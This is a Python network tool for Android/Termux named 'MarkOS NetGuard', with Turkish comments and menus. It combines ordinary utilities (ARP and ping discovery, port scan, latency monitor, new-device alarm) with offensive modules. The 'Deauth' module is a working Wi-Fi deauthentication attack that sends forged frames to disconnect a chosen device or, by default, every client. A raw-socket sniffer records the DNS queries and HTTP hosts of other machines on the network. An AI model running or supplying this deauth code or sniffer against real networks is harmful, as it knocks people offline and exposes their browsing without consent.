
#!/usr/bin/env python3
# ============================================================
#  MarkOS NetGuard v3.2-Termux  //  Saf Socket Ag Izleyici
#  Scapy GEREKMEZ - Android/Termux uyumlu
#  Kurulum : pkg install python tsu root-repo && pip install colorama
#  Calistir: tsu -c "python3 markos3.py"
# ============================================================
import os
import sys
import re
import socket
import struct
import select
import subprocess
import threading
import time
from datetime import datetime

try:
    from colorama import Fore, init
    init(autoreset=True)
except ImportError:
    print("[!] pip install colorama")
    sys.exit(1)

IS_ROOT = (os.geteuid() == 0) if hasattr(os, "geteuid") else False
PRINT_LOCK = threading.Lock()
IFACE_DEFAULT = "wlan0"

VENDORS = {
    "00:1a:11": "Google", "3c:5a:b4": "Google", "f4:f5:d8": "Google",
    "00:1b:63": "Apple", "ac:de:48": "Apple", "f0:18:98": "Apple",
    "00:50:56": "VMware", "08:00:27": "VirtualBox", "52:54:00": "QEMU",
    "b8:27:eb": "RaspberryPi", "dc:a6:32": "RaspberryPi",
    "c8:d3:a3": "TP-Link", "50:c7:bf": "TP-Link", "84:16:f9": "TP-Link",
    "18:e8:29": "Xiaomi", "64:09:80": "Xiaomi", "78:11:e7": "Xiaomi",
    "00:1d:7e": "Cisco", "00:26:99": "Cisco", "9c:b6:d0": "Samsung",
    "00:1e:58": "D-Link", "00:0c:29": "VMware", "00:16:32": "SuperMicro",
}


# ---------------- yardimcilar ----------------
def vendor(mac):
    if not mac or mac == "?":
        return "?"
    return VENDORS.get(mac.lower()[:8], "Bilinmiyor")


def mac_str(b):
    return ":".join(f"{x:02x}" for x in b)


def ip_str(b):
    return ".".join(str(x) for x in b)


def temizle():
    os.system("cls" if os.name == "nt" else "clear")


def banner():
    print(Fore.CYAN + "=" * 62)
    print(f"{Fore.GREEN}  MarkOS NetGuard v3.2-Termux  //  Saf Socket Izleyici")
    root_durum = f"{Fore.GREEN}EVET" if IS_ROOT else f"{Fore.RED}HAYIR (sinirli mod)"
    print(f"{Fore.BLUE}  Root: {root_durum}{Fore.BLUE}  |  Scapy gerekmez")
    print(Fore.CYAN + "=" * 62)


# ---------------- ag bilgisi (coklu fallback) ----------------
def ag_bilgisi():
    ip, gw, iface = "127.0.0.1", None, IFACE_DEFAULT

    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
    except Exception:
        pass

    try:
        with open("/proc/net/route") as f:
            next(f)
            for line in f:
                p = line.split()
                if len(p) >= 3 and p[1] == "00000000" and p[2] != "00000000":
                    iface = p[0]
                    g = p[2]
                    gw = ".".join(str(int(g[i:i + 2], 16)) for i in (6, 4, 2, 0))
                    break
    except Exception:
        pass

    if not gw:
        try:
            out = subprocess.check_output(["ip", "route"], text=True,
                                          stderr=subprocess.DEVNULL)
            for line in out.splitlines():
                if line.startswith("default via"):
                    p = line.split()
                    gw = p[2]
                    if "dev" in p:
                        iface = p[p.index("dev") + 1]
                    break
        except Exception:
            pass

    if not gw:
        for prop in ("dhcp.wlan0.gateway", "dhcp.eth0.gateway", "net.dns1"):
            try:
                v = subprocess.check_output(["getprop", prop], text=True,
                                            stderr=subprocess.DEVNULL).strip()
                if re.match(r"^\d+\.\d+\.\d+\.\d+$", v):
                    gw = v
                    break
            except Exception:
                pass

    if not gw and ip.count(".") == 3:
        gw = ".".join(ip.split(".")[:3]) + ".1"

    return ip, gw, iface


def ap_bssid_bul(iface, gw):
    try:
        out = subprocess.check_output(["iw", "dev", iface, "link"], text=True,
                                      stderr=subprocess.DEVNULL)
        m = re.search(r"Connected to ([0-9a-fA-F:]{17})", out)
        if m:
            return m.group(1).lower()
    except Exception:
        pass

    if gw:
        try:
            out = subprocess.check_output(["ip", "neigh"], text=True,
                                          stderr=subprocess.DEVNULL)
            for line in out.splitlines():
                if line.startswith(gw) and "lladdr" in line:
                    return line.split("lladdr")[1].split()[0].lower()
        except Exception:
            pass

        try:
            with open("/proc/net/arp") as f:
                next(f)
                for line in f:
                    p = line.split()
                    if p and p[0] == gw:
                        return p[3].lower()
        except Exception:
            pass

    return None


# ---------------- 1) ARP taramasi (root, AF_PACKET) ----------------
def arp_tara():
    my_ip, gw, iface = ag_bilgisi()
    temel = ".".join(my_ip.split(".")[:3])
    print(Fore.CYAN + f"[*] {temel}.0/24 ARP taramasi ({iface})...\n")

    try:
        my_mac = open(f"/sys/class/net/{iface}/address").read().strip()
    except Exception:
        my_mac = "00:00:00:00:00:00"

    sonuc = {}
    lock = threading.Lock()

    def tek(i):
        hedef_ip = f"{temel}.{i}"
        try:
            s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0003))
            s.bind((iface, 0))
            s.settimeout(0.05)

            eth = (b"\xff" * 6
                   + bytes.fromhex(my_mac.replace(":", ""))
                   + struct.pack("!H", 0x0806))
            arp = struct.pack("!HHBBH6s4s6s4s",
                              1, 0x0800, 6, 4, 1,
                              bytes.fromhex(my_mac.replace(":", "")),
                              socket.inet_aton(my_ip),
                              b"\x00" * 6,
                              socket.inet_aton(hedef_ip))
            s.send(eth + arp + b"\x00" * 18)

            bitis = time.time() + 1.0
            while time.time() < bitis:
                r, _, _ = select.select([s], [], [], 0.1)
                if not r:
                    continue
                frame = s.recv(2048)
                if len(frame) > 42 and frame[12:14] == b"\x08\x06":
                    if ip_str(frame[28:32]) == hedef_ip and frame[6:12] != b"\x00" * 6:
                        with lock:
                            sonuc[hedef_ip] = mac_str(frame[22:28])
                        break
            s.close()
        except Exception:
            pass

    ts = [threading.Thread(target=tek, args=(i,), daemon=True) for i in range(1, 255)]
    for t in ts:
        t.start()
    for t in ts:
        t.join()

    if not sonuc:
        print(Fore.YELLOW + "[-] ARP yaniti alinamadi, ping moduna geciliyor.")
        return ping_tara()

    print(Fore.GREEN + f"[+] {len(sonuc)} cihaz:\n")
    print(f"  {'IP':<16}{'MAC':<20}{'Uretici':<16}")
    print("  " + "-" * 52)
    for ip in sorted(sonuc, key=lambda x: [int(o) for o in x.split(".")]):
        mac = sonuc[ip]
        tag = Fore.MAGENTA + "  <-- modem" if ip == gw else ""
        print(f"  {ip:<16}{mac:<20}{Fore.CYAN}{vendor(mac):<16}{Fore.WHITE}{tag}")
    input(Fore.CYAN + "\nENTER...")


# ---------------- 1b) ping taramasi (rootsuz) ----------------
def ping_tara():
    my_ip, gw, _ = ag_bilgisi()
    temel = ".".join(my_ip.split(".")[:3])
    print(Fore.CYAN + f"[*] Rootsuz mod: {temel}.0/24 ping taramasi...\n")

    canli = []
    lock = threading.Lock()

    def work(ip):
        r = subprocess.run(["ping", "-c", "1", "-W", "1", ip],
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        if r.returncode == 0:
            with lock:
                canli.append(ip)

    ts = [threading.Thread(target=work, args=(f"{temel}.{i}",), daemon=True)
          for i in range(1, 255)]
    for t in ts:
        t.start()
    for t in ts:
        t.join()

    arp = {}
    try:
        out = subprocess.check_output(["ip", "neigh"], text=True,
                                      stderr=subprocess.DEVNULL)
        for line in out.splitlines():
            m = re.match(r"(\d+\.\d+\.\d+\.\d+)\s+dev\s+\S+\s+lladdr\s+([0-9a-f:]{17})", line)
            if m:
                arp[m.group(1)] = m.group(2)
    except Exception:
        pass
    if not arp:
        try:
            with open("/proc/net/arp") as f:
                next(f)
                for line in f:
                    p = line.split()
                    if len(p) >= 4 and p[3] != "00:00:00:00:00:00":
                        arp[p[0]] = p[3]
        except Exception:
            pass

    print(Fore.GREEN + f"[+] {len(canli)} canli cihaz:\n")
    print(f"  {'IP':<16}{'MAC':<20}{'Uretici':<16}")
    print("  " + "-" * 52)
    for ip in sorted(canli, key=lambda x: [int(o) for o in x.split(".")]):
        mac = arp.get(ip, "?")
        tag = Fore.MAGENTA + "  <-- modem" if ip == gw else ""
        print(f"  {ip:<16}{mac:<20}{Fore.CYAN}{vendor(mac):<16}{Fore.WHITE}{tag}")
    input(Fore.CYAN + "\nENTER...")


# ---------------- 2) Sniff (root, AF_PACKET) ----------------
def sniff_modul(sure=60):
    my_ip, gw, iface = ag_bilgisi()
    print(Fore.CYAN + f"[*] {iface} uzerinde {sure}sn DNS/HTTP izleme...\n")

    if not IS_ROOT:
        print(Fore.RED + "[!] Root gerekli. 'tsu -c \"python3 markos3.py\"' ile calistir.")
        input(Fore.CYAN + "ENTER...")
        return

    try:
        s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0003))
        s.bind((iface, 0))
    except PermissionError:
        print(Fore.RED + "[!] Raw socket izni yok.")
        input(Fore.CYAN + "ENTER...")
        return
    except Exception as e:
        print(Fore.RED + f"[!] Socket hatasi: {e}")
        input(Fore.CYAN + "ENTER...")
        return

    istat = {}
    bitis = time.time() + sure

    while time.time() < bitis:
        r, _, _ = select.select([s], [], [], 0.5)
        if not r:
            continue
        frame = s.recv(65535)
        try:
            if len(frame) < 54:
                continue
            if struct.unpack("!H", frame[12:14])[0] != 0x0800:
                continue

            ip_pkt = frame[14:]
            ihl = (ip_pkt[0] & 0xF) * 4
            proto = ip_pkt[9]
            if proto not in (6, 17):
                continue

            src = ip_str(ip_pkt[12:16])
            l4 = ip_pkt[ihl:]

            if proto == 17 and len(l4) >= 8:
                dport = struct.unpack("!H", l4[2:4])[0]
                if dport == 53:
                    dns = l4[8:]
                    i, labels = 12, []
                    while i < len(dns) and dns[i] != 0:
                        ln = dns[i]
                        labels.append(dns[i + 1:i + 1 + ln].decode(errors="ignore"))
                        i += 1 + ln
                    q = ".".join(labels)
                    if q:
                        istat.setdefault(src, set()).add("DNS " + q)
                        print(Fore.YELLOW + f"[DNS ] {src:<15} -> {q}")

            elif proto == 6 and len(l4) >= 20:
                dport = struct.unpack("!H", l4[2:4])[0]
                if dport in (80, 8080):
                    off = ((l4[12] >> 4) & 0xF) * 4
                    m = re.search(rb"Host:\s*([^\r\n]+)", l4[off:])
                    if m:
                        host = m.group(1).decode(errors="ignore")
                        istat.setdefault(src, set()).add("HTTP " + host)
                        print(Fore.BLUE + f"[HTTP] {src:<15} -> {host}")
        except Exception:
            continue

    s.close()
    print(Fore.MAGENTA + "\n--- Ozet ---")
    if not istat:
        print(Fore.YELLOW + "  Trafik yakalanamadi.")
    for src in sorted(istat):
        print(Fore.GREEN + f"{src}:")
        for e in sorted(istat[src])[:8]:
            print(f"    {e}")
    input(Fore.CYAN + "\nENTER...")


# ---------------- 3) Monitor mod ----------------
def monitor_moda_gec():
    my_ip, gw, iface = ag_bilgisi()
    if not IS_ROOT:
        print(Fore.RED + "[!] Root gerekli (tsu).")
        input(Fore.CYAN + "ENTER...")
        return iface

    print(Fore.CYAN + f"[*] {iface} monitor moda aliniyor...")
    subprocess.run(["ip", "link", "set", iface, "down"], stderr=subprocess.DEVNULL)
    r = subprocess.run(["iw", "dev", iface, "set", "type", "monitor"],
                       capture_output=True, text=True)
    subprocess.run(["ip", "link", "set", iface, "up"], stderr=subprocess.DEVNULL)

    if r.returncode == 0:
        print(Fore.GREEN + f"[+] {iface} monitor modda.")
    else:
        print(Fore.RED + f"[!] Basarisiz: {r.stderr.strip()}")
        print(Fore.YELLOW + "    Wi-Fi cipiniz monitor mod desteklemiyor olabilir.")
    input(Fore.CYAN + "ENTER...")
    return iface


# ---------------- 4) Deauth ----------------
def deauth_modul():
    if not IS_ROOT:
        print(Fore.RED + "[!] Deauth icin root gerekli. Once 'tsu' calistir.")
        input(Fore.CYAN + "ENTER...")
        return

    my_ip, gw, iface = ag_bilgisi()
    print(Fore.BLUE + f"[i] Arayuz: {iface} | Gateway: {gw}")
    arayuz = input(Fore.CYAN + f"[?] Arayuz [{iface}]: ").strip() or iface

    print(Fore.CYAN + "[*] AP BSSID otomatik araniyor...")
    bssid = ap_bssid_bul(arayuz, gw)
    if bssid:
        print(Fore.GREEN + f"[+] AP BSSID: {bssid}")
    else:
        print(Fore.YELLOW + "[-] Bulunamadi.")
        bssid = input(Fore.CYAN + "[?] AP BSSID elle: ").strip()

    if not re.match(r"^[0-9a-fA-F]{2}(:[0-9a-fA-F]{2}){5}$", bssid or ""):
        print(Fore.RED + f"[!] Gecersiz MAC: {bssid}")
        input(Fore.CYAN + "ENTER...")
        return

    hedef = input(Fore.CYAN + "[?] Cihaz MAC [tumu=ff:ff:ff:ff:ff:ff]: ").strip() or "ff:ff:ff:ff:ff:ff"
    adet = input(Fore.CYAN + "[?] Adet [10]: ").strip()
    adet = int(adet) if adet.isdigit() else 10

    try:
        s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
        s.bind((arayuz, 0))
    except Exception as e:
        print(Fore.RED + f"[!] Raw socket acilamadi: {e}")
        print(Fore.YELLOW + "    Arayuz monitor modda mi? [3] ile deneyin.")
        input(Fore.CYAN + "ENTER...")
        return

    pkt = (struct.pack("!H", 0x00C0) + b"\x00\x00"
           + bytes.fromhex(hedef.replace(":", ""))
           + bytes.fromhex(bssid.replace(":", ""))
           + bytes.fromhex(bssid.replace(":", ""))
           + struct.pack("!H", 0) + struct.pack("!H", 7))

    print(Fore.YELLOW + f"[*] {adet} deauth -> {hedef} via {bssid}")
    for i in range(adet):
        try:
            s.send(pkt)
            print(Fore.RED + f"  [{i + 1}/{adet}] gonderildi")
            time.sleep(0.1)
        except Exception as e:
            print(Fore.RED + f"[!] {e}")
            break
    s.close()
    print(Fore.GREEN + "[+] Tamamlandi.")
    input(Fore.CYAN + "\nENTER...")


# ---------------- 5) Gecikme izleyici ----------------
def gecikme_izle():
    my_ip, gw, _ = ag_bilgisi()
    hedef = gw or "127.0.0.1"
    print(Fore.CYAN + f"[*] {hedef} gecikme izleme (CTRL+C)...\n")
    anomali = 0
    try:
        while True:
            t0 = time.perf_counter()
            s = socket.socket()
            s.settimeout(1.5)
            s.connect_ex((hedef, 80))
            s.close()
            ms = round((time.perf_counter() - t0) * 1000, 2)
            if ms > 250:
                anomali += 1
                print(Fore.RED + f"[{datetime.now():%H:%M:%S}] [!] YAVASLAMA: {ms} ms")
            else:
                print(Fore.GREEN + f"[{datetime.now():%H:%M:%S}] OK {ms} ms")
            time.sleep(2)
    except KeyboardInterrupt:
        print(Fore.CYAN + f"\n[i] Anomali toplam: {anomali}")
        input(Fore.CYAN + "ENTER...")


# ---------------- 6) Port tarama ----------------
def port_tara():
    hedef = input(Fore.CYAN + "[?] IP [127.0.0.1]: ").strip() or "127.0.0.1"
    portlar = {21: "FTP", 22: "SSH", 23: "Telnet", 53: "DNS", 80: "HTTP",
               443: "HTTPS", 3306: "MySQL", 3389: "RDP", 8080: "HTTP-Alt"}
    print()
    for p, ad in portlar.items():
        s = socket.socket()
        s.settimeout(0.4)
        if s.connect_ex((hedef, p)) == 0:
            print(Fore.RED + f"[!] ACIK: {p} ({ad})")
        s.close()
    print(Fore.GREEN + "\n[+] Port denetimi bitti.")
    input(Fore.CYAN + "ENTER...")


# ---------------- 7) Yeni cihaz alarmi ----------------
def cihaz_alarmi():
    my_ip, gw, _ = ag_bilgisi()
    temel = ".".join(my_ip.split(".")[:3])
    print(Fore.CYAN + f"[*] {temel}.0/24 60sn'de bir taranacak. (CTRL+C cik)\n")
    bilinen = set()

    def tarama():
        bulunan = set()
        lock = threading.Lock()

        def ping(ip):
            r = subprocess.run(["ping", "-c", "1", "-W", "1", ip],
                               stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            if r.returncode == 0:
                with lock:
                    bulunan.add(ip)

        ts = [threading.Thread(target=ping, args=(f"{temel}.{i}",), daemon=True)
              for i in range(1, 255)]
        for t in ts:
            t.start()
        for t in ts:
            t.join()
        return bulunan

    try:
        while True:
            simdi = tarama()
            for ip in sorted(simdi - bilinen):
                print(Fore.RED + f"[{datetime.now():%H:%M:%S}] [!] YENI CIHAZ: {ip}")
            for ip in sorted(bilinen - simdi):
                print(Fore.YELLOW + f"[{datetime.now():%H:%M:%S}] [-] Cihaz dustu: {ip}")
            bilinen |= simdi
            time.sleep(60)
    except KeyboardInterrupt:
        print(Fore.CYAN + "\n[i] Alarm izleme durduruldu.")
        input(Fore.CYAN + "ENTER...")


# ---------------- menu ----------------
def menu():
    global IFACE_DEFAULT
    while True:
        temizle()
        banner()
        my_ip, gw, iface = ag_bilgisi()
        IFACE_DEFAULT = iface
        print(Fore.BLUE + f"\n[i] IP: {my_ip} | GW: {gw} | Arayuz: {iface}\n")
        print(f"""{Fore.GREEN} [1] {Fore.WHITE}Cihaz Kesfi  ({'ARP/root' if IS_ROOT else 'ping/rootsuz'})
{Fore.GREEN} [2] {Fore.WHITE}Sniff: DNS + HTTP izleme      (root)
{Fore.GREEN} [3] {Fore.WHITE}Monitor Moda Gec             (root)
{Fore.GREEN} [4] {Fore.WHITE}Deauth - Cihaz Dusur         (root)
{Fore.GREEN} [5] {Fore.WHITE}Gecikme / Anomali Izleyici
{Fore.GREEN} [6] {Fore.WHITE}Port Tarama
{Fore.GREEN} [7] {Fore.WHITE}Yeni Cihaz Alarmi
{Fore.RED} [0] {Fore.WHITE}Cikis""")

        sec = input(Fore.CYAN + "\nMarkOS > ").strip()

        try:
            if sec == "1":
                arp_tara() if IS_ROOT else ping_tara()
            elif sec == "2":
                d = input(Fore.CYAN + "Sure (sn) [60]: ").strip()
                sniff_modul(int(d) if d.isdigit() else 60)
            elif sec == "3":
                monitor_moda_gec()
            elif sec == "4":
                deauth_modul()
            elif sec == "5":
                gecikme_izle()
            elif sec == "6":
                port_tara()
            elif sec == "7":
                cihaz_alarmi()
            elif sec == "0":
                print(Fore.YELLOW + "\nCikis yapiliyor...")
                break
            else:
                print(Fore.RED + "Gecersiz secim!")
                time.sleep(1)
        except KeyboardInterrupt:
            print(Fore.CYAN + "\n[i] Islem iptal edildi.")
            continue


if __name__ == "__main__":
    menu()
